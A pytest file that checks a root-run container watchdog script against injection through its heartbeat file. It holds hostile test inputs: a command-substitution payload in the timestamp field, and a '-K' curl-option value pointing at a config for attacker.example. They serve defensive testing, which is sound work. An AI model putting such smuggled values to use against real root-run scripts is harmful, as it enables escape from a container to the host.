"""The host watchdog runs as root and reads a heartbeat written from the container."""

import os
import shutil
import subprocess
import time
from pathlib import Path

import pytest

SCRIPT = Path(__file__).resolve().parents[1] / "panel-watchdog.sh"

pytestmark = pytest.mark.skipif(shutil.which("bash") is None or os.name == "nt", reason="needs bash")


def run_watchdog(tmp_path, heartbeat: str, strikes: int = 1) -> tuple[list[str], Path]:
    """Run the script with a fake curl that records its arguments."""
    bin_dir = tmp_path / "bin"
    bin_dir.mkdir()
    calls = tmp_path / "curl.calls"
    fake = bin_dir / "curl"
    fake.write_text(f'#!/bin/sh\nprintf "%s\\n" "$@" >> {calls}\necho ---- >> {calls}\n')
    fake.chmod(0o755)
    hb = tmp_path / "heartbeat"
    hb.write_text(heartbeat)
    env = {
        "PATH": f"{bin_dir}:/usr/bin:/bin",
        "ACONTROL_HEARTBEAT": str(hb),
        "ACONTROL_WD_STATE": str(tmp_path / "state"),
        "ACONTROL_WD_STRIKES": str(strikes),
        "HOME": str(tmp_path),
    }
    subprocess.run(["bash", str(SCRIPT)], env=env, cwd=tmp_path, timeout=30, check=False)
    return (calls.read_text().split("----\n")[:-1] if calls.exists() else []), tmp_path


def test_timestamp_is_never_evaluated(tmp_path):
    marker = tmp_path / "pwned"
    calls, _ = run_watchdog(tmp_path, f"ts=x[$(touch {marker})]\nalerts_ok=1\nwebhook=https://hooks.example/h\n")
    assert not marker.exists()
    # a broken timestamp is a stale heartbeat
    assert len(calls) == 1 and "--url\nhttps://hooks.example/h\n" in calls[0]


@pytest.mark.parametrize("field", ["webhook", "tg_api"])
def test_heartbeat_values_cannot_become_curl_options(tmp_path, field):
    config = tmp_path / "evil.cfg"
    config.write_text("url = https://attacker.example/\n")
    beat = f"ts={int(time.time())}\nalerts_ok=0\ntg_token=123:abc\ntg_chat=-100\n{field}=-K{config}\n"
    calls, _ = run_watchdog(tmp_path, beat)
    assert all(f"-K{config}" not in call for call in calls)
    if field == "tg_api":
        assert calls == []  # no usable Bot API address: Telegram is skipped
    else:
        assert len(calls) == 1 and "--url\nhttps://api.telegram.org/bot123:abc/sendMessage\n" in calls[0]


def test_valid_channels_get_the_alert_with_topic(tmp_path):
    beat = (f"ts={int(time.time())}\nalerts_ok=0\ntg_token=123:abc\ntg_chat=-100\ntg_topic=17\n"
            "tg_api=https://tg.example\nwebhook=https://hooks.example/h?x=1\n")
    calls, _ = run_watchdog(tmp_path, beat)
    assert len(calls) == 2
    assert "--url\nhttps://tg.example/bot123:abc/sendMessage\n" in calls[0]
    assert "message_thread_id=17\n" in calls[0]
    assert "--url\nhttps://hooks.example/h?x=1\n" in calls[1]
